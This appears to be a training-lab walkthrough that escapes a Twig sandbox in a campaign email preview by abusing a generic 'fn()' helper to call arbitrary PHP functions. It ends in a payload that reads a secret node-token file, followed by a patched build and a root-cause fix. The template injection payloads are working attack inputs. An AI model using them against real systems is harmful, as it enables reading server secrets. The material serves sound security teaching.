# SSTI-07 · Campaign emails: escaping a Twig sandbox through a helper

**Account:** `elena.rossi` (marketing) · **Feature:** Templates → Campaigns → Preview ·
**Request:** `POST /templates/campaigns/<campaignId>/preview` (`subject`, `body`) ·
**Engine:** Twig 3.31.1 with `SandboxExtension` on PHP 8.3.37

Every payload and result below was run against the vulnerable and the secure build of the
`render-campaigns` service. The node token shown is from a test run; yours differs after every reset.

## 1. Campaigns are Twig templates

Open **Templates → Campaigns** and a campaign such as the winter offer. Unlike the transactional e-mails in
SSTI-02, campaign bodies are written in Twig on purpose:

```twig
<p>Hi {{ contact.first_name|default('there') }},</p>
{% if offer.discount > 10 %}<p>Use code <strong>{{ offer.code|upper }}</strong> before {{ offer.expires|date('j M Y') }}.</p>{% endif %}
```

Evaluation is the feature here, so `{{ 7*7 }}` showing `49` proves nothing by itself.

## 2. Map the sandbox

The usual Twig escapes are refused, and the errors tell you why:

| Body | Preview shows |
|---|---|
| `{{ 7*7 }}` | `49` |
| `{{ ['a']\|map('upper')\|join }}` | `Template error: Filter "map" is not allowed (line 1).` |
| `{{ range(1,3)\|join }}` | `Template error: Function "range" is not allowed (line 1).` |
| `{{ contact.first_name\|title }}` | `Template error: Filter "title" is not allowed (line 1).` |
| `{% include 'x' %}` | `Template error: Tag "include" is not allowed (line 1).` |

Those are Twig `SecurityPolicy` errors: a sandbox with an allow-list of tags, filters and functions. The
callable-string tricks from SSTI-02 (`map('file_get_contents')`) do not work in a sandbox, and the context
holds only plain arrays, so there are no objects whose methods could be called.

## 3. Find the helper

The editor's help panel lists formatting helpers, among them `fn('ucfirst', contact.first_name)`. Test it,
then test something that has nothing to do with formatting:

| Body | Preview shows |
|---|---|
| `{{ fn('ucfirst', contact.first_name) }}` | `Amara` |
| `{{ fn('phpversion') }}` | `8.3.37` |
| `{{ fn('is_readable', '/srv/worker/secrets/node-token') ? 'yes' : 'no' }}` | `yes` |

`fn()` calls **any** PHP function by name, like the `function()` helper of some PHP CMS integrations. The
sandbox allowed the *function* `fn`; it cannot see which PHP function `fn` calls.

## 4. Complete the lab

```twig
{{ fn('file_get_contents', '/srv/worker/secrets/node-token') }}
```

The preview shows the node token (`5cd4662671fa285b243a94af405e95bd` in our run). The validator sees it in
the preview HTML and marks the lab solved.

## 5. The secure build

Switch to **Run against the patched build**. The same sandbox and policy are in place, but `fn` no longer
exists. `{{ fn('file_get_contents', '/srv/worker/secrets/node-token') }}` now gives *The template could not
be rendered.* Legitimate templates keep working, `{{ 7*7 }}` still shows `49`, and the narrow helpers remain
available (`{{ money(240, 'GBP') }}` shows `£240.00`).

## Root cause and fix

A sandbox is only as strong as what it exposes. Twig's `SecurityPolicy` checks names (tags, filters,
functions, methods, properties); a helper that dispatches to arbitrary PHP functions turns one allowed name
into all of PHP. Expose narrow helpers with fixed behaviour, keep the context to plain data, and review every
helper added to a sandboxed environment as an API.
